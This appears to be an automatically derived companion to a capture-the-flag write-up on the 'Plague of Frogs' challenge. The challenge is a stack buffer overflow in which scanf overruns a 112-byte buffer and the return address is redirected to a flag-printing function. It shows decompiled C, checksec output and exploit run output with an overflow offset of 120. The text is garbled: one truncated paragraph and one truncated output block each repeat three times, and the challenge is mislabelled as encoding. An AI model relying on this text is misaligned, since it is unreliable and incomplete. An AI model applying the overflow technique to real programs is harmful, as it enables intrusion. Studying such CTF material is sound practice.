# Plague of Frogs

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C1E1D40B047E14F7`
> Repository: Dvd848/CTFs
> Original path: 2023_BasmachAlpha/2_Plague_of_frogs.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2023_BasmachAlpha/2_Plague_of_frogs.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2023 BasmachAlpha
**Difficulty:** 

## Description

“I will smite all your territory with frogs. So the river shall bring forth frogs abundantly, which shall go up and come into your house, into your bedroom, on your bed, into the houses of your servants, on your people, into your ovens, and into your kneading bowls. And the frogs shall come up on you, on your people, and on all your servants.” (Exodus 8:2-4). You will be delving into the tale of the puzzling demise of frogs that troubled the wetlands. Can you unveil the enigmas concealed within and crack the puzzle? A binary file and a server address were attached.

## Concept

“I will smite all your territory with frogs. So the river shall bring forth frogs abundantly, which shall go up and come into your house, into your bedroom, on your bed, into the houses of your servants, on your people, into your ovens, and into your kneading bowls. And the frogs shall come up on you, on your people, and on all your servants.” (Exodus 8:2-4). You will be delving into the tale of the puzzling demise of frogs that troubled the wetlands. Can you unveil the enigmas concealed within and crack the puzzle? A binary file and a server address were attached.

## Objective

Reproduce the documented solution for Plague of Frogs and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, pwntools, checksec, file, ghidra

## Phases

### exploitation: Solution

Let's run the attached binary: The program reads a name from the user, prints it and exits. Inspecting the disassembly with Ghidra, we can see a very simple main function: We can also spot a clear vulnerability: scanf reads up to 129 bytes into a buffer of 112 bytes! We might be able to use this to overwrite the return address and jump somewhere else. Where to? Well, luckily we have the following function as well: This function will print the flag. One last check before we proceed: No canary, no

```bash
┌──(user@kali)-[/media/sf_CTFs/basmach/Plague_of_frogs]
└─$ ./frog
What is your name?
test
Goodbye test!
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/basmach/Plague_of_frogs]
└─$ checksec ./frog
[*] '/media/sf_CTFs/basmach/Plague_of_frogs/frog'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Plague_of_frogs]
└─$ python3 exploit.py
[*] '/media/sf_CTFs/basmach/Plague_of_frogs/frog'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Starting local process '/media/sf_CTFs/basmach/Plague_of_frogs/frog': pid 2420
[*] Process '/media/sf_CTFs/basmach/Plague_of_frogs/frog' stopped with exit code -11 (SIGSEGV) (pid 2420)
[+] Parsing corefile...: Done                                                                                                                                                      [*] '/media/sf_CTFs/basmach/Plague_of_frogs/core.2420'
    Arch:      amd64-64-little
    RIP:       0x4012de
    RSP:       0x7ffece2b0cd8
    Exe:       '/media/sf_CTFs/basmach/Plague_of_frogs/frog' (0x400000)
    Fault:     0x6161616161616170
[*] Overflow offset: 120
[*] jump() address

### exploitation: Solution (command 2)

Let's run the attached binary: The program reads a name from the user, prints it and exits. Inspecting the disassembly with Ghidra, we can see a very simple main function: We can also spot a clear vulnerability: scanf reads up to 129 bytes into a buffer of 112 bytes! We might be able to use this to overwrite the return address and jump somewhere else. Where to? Well, luckily we have the following function as well: This function will print the flag. One last check before we proceed: No canary, no

```c
undefined8 main(void)
{
  undefined local_78 [112];
  
  puts("What is your name? ");
  fflush(stdout);
  __isoc99_scanf("%129s",local_78);
  printf("Goodbye %s!\n",local_78);
  return 0;
}
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/basmach/Plague_of_frogs]
└─$ checksec ./frog
[*] '/media/sf_CTFs/basmach/Plague_of_frogs/frog'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Plague_of_frogs]
└─$ python3 exploit.py
[*] '/media/sf_CTFs/basmach/Plague_of_frogs/frog'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Starting local process '/media/sf_CTFs/basmach/Plague_of_frogs/frog': pid 2420
[*] Process '/media/sf_CTFs/basmach/Plague_of_frogs/frog' stopped with exit code -11 (SIGSEGV) (pid 2420)
[+] Parsing corefile...: Done                                                                                                                                                      [*] '/media/sf_CTFs/basmach/Plague_of_frogs/core.2420'
    Arch:      amd64-64-little
    RIP:       0x4012de
    RSP:       0x7ffece2b0cd8
    Exe:       '/media/sf_CTFs/basmach/Plague_of_frogs/frog' (0x400000)
    Fault:     0x6161616161616170
[*] Overflow offset: 120
[*] jump() address

### exploitation: Solution (command 3)

Let's run the attached binary: The program reads a name from the user, prints it and exits. Inspecting the disassembly with Ghidra, we can see a very simple main function: We can also spot a clear vulnerability: scanf reads up to 129 bytes into a buffer of 112 bytes! We might be able to use this to overwrite the return address and jump somewhere else. Where to? Well, luckily we have the following function as well: This function will print the flag. One last check before we proceed: No canary, no

```c
undefined8 jump(void)
{
  ssize_t sVar1;
  undefined8 local_28;
  undefined8 local_20;
  undefined8 local_18;
  undefined2 local_10;
  int local_c;
  
  local_28 = 0;
  local_20 = 0;
  local_18 = 0;
  local_10 = 0;
  local_c = open("flag",0x100);
  sVar1 = read(local_c,&local_28,0x1a);
  if (sVar1 != 0x1a) {
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  puts((char *)&local_28);
  fflush(stdout);
  return 0;
}
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/basmach/Plague_of_frogs]
└─$ checksec ./frog
[*] '/media/sf_CTFs/basmach/Plague_of_frogs/frog'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Plague_of_frogs]
└─$ python3 exploit.py
[*] '/media/sf_CTFs/basmach/Plague_of_frogs/frog'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Starting local process '/media/sf_CTFs/basmach/Plague_of_frogs/frog': pid 2420
[*] Process '/media/sf_CTFs/basmach/Plague_of_frogs/frog' stopped with exit code -11 (SIGSEGV) (pid 2420)
[+] Parsing corefile...: Done                                                                                                                                                      [*] '/media/sf_CTFs/basmach/Plague_of_frogs/core.2420'
    Arch:      amd64-64-little
    RIP:       0x4012de
    RSP:       0x7ffece2b0cd8
    Exe:       '/media/sf_CTFs/basmach/Plague_of_frogs/frog' (0x400000)
    Fault:     0x6161616161616170
[*] Overflow offset: 120
[*] jump() address

## Source

- Repository: `Dvd848/CTFs`
- Path: `2023_BasmachAlpha/2_Plague_of_frogs.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2023_BasmachAlpha/2_Plague_of_frogs.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
